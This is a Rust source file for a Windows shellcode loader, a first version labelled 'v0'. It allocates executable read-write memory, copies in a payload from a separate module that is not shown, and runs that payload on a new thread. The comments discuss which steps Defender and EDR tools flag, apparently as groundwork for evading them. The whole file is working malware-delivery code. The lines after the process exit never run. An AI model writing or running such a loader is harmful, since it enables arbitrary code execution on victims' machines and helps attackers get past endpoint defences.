mod payload;
mod win32;

use std::mem;
use std::ptr;
use win32::*;

fn main() -> Result<(), String> {
    let len = payload::PAYLOAD.len();
    println!("[v0] payload length: {len} bytes");

    // ------------------------------------------------------------------
    // 1. Allocate an RWX region directly.
    //
    // PAGE_EXECUTE_READWRITE (0x40) is the single loudest static and
    // behavioural signal a loader can emit: Defender's AMSI memory scanner,
    // EDR callbacks, and CAPA all treat "allocate RWX + write + execute"
    // as shellcode staging.
    // ------------------------------------------------------------------
    let exec_mem = unsafe {
        VirtualAlloc(
            ptr::null_mut(),
            len,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        )
    };
    if exec_mem.is_null() {
        let err = unsafe { GetLastError() };
        return Err(format!("VirtualAlloc failed (GetLastError = {err:#x})"));
    }
    println!("[v0] RWX buffer allocated at {:p}", exec_mem);

    // ------------------------------------------------------------------
    // 2. Copy the shellcode into the executable buffer.
    //
    // `copy_nonoverlapping` is exactly `memcpy`; the two regions cannot
    // alias because the source is the read-only `.rdata` section.
    // ------------------------------------------------------------------
    unsafe {
        ptr::copy_nonoverlapping(payload::PAYLOAD.as_ptr(), exec_mem as *mut u8, len);
    }
    println!("[v0] shellcode copied into buffer");

    // ------------------------------------------------------------------
    // 3. Create a local thread starting at the buffer, then wait for it.
    //
    // `transmute` from `*mut c_void` to `Option<unsafe extern "system" fn>`
    // is sound on x64: `Option<fn>` is niche-optimised to the raw function
    // pointer, and data/function pointers share the same representation.
    // ------------------------------------------------------------------
    let start_fn: LpthreadStartRoutine = unsafe { mem::transmute(exec_mem) };
    let h_thread = unsafe {
        CreateThread(
            ptr::null_mut(),
            0,
            start_fn,
            ptr::null_mut(),
            0,
            ptr::null_mut(),
        )
    };
    if h_thread.is_null() {
        let err = unsafe { GetLastError() };
        unsafe { VirtualFree(exec_mem, 0, MEM_RELEASE) };
        return Err(format!("CreateThread failed (GetLastError = {err:#x})"));
    }
    println!("[v0] thread created: {:p}", h_thread);

    let wait = unsafe { WaitForSingleObject(h_thread, INFINITE) };
    if wait == 0xFFFF_FFFF {
        let err = unsafe { GetLastError() };
        eprintln!("[v0] WaitForSingleObject failed (GetLastError = {err:#x})");
    } else {
        println!("[v0] thread finished (wait status = {wait:#x})");
    }

    // ------------------------------------------------------------------
    // 4. Cleanup.
    // ------------------------------------------------------------------
    // Kill the process immediately — prevents the Rust runtime from performing
// its teardown while kernel-side shellcode threads may still be finishing.
// This is standard practice in shellcode loaders.
    unsafe { std::process::exit(0) };
    println!("[v0] handles released");
    Ok(())
}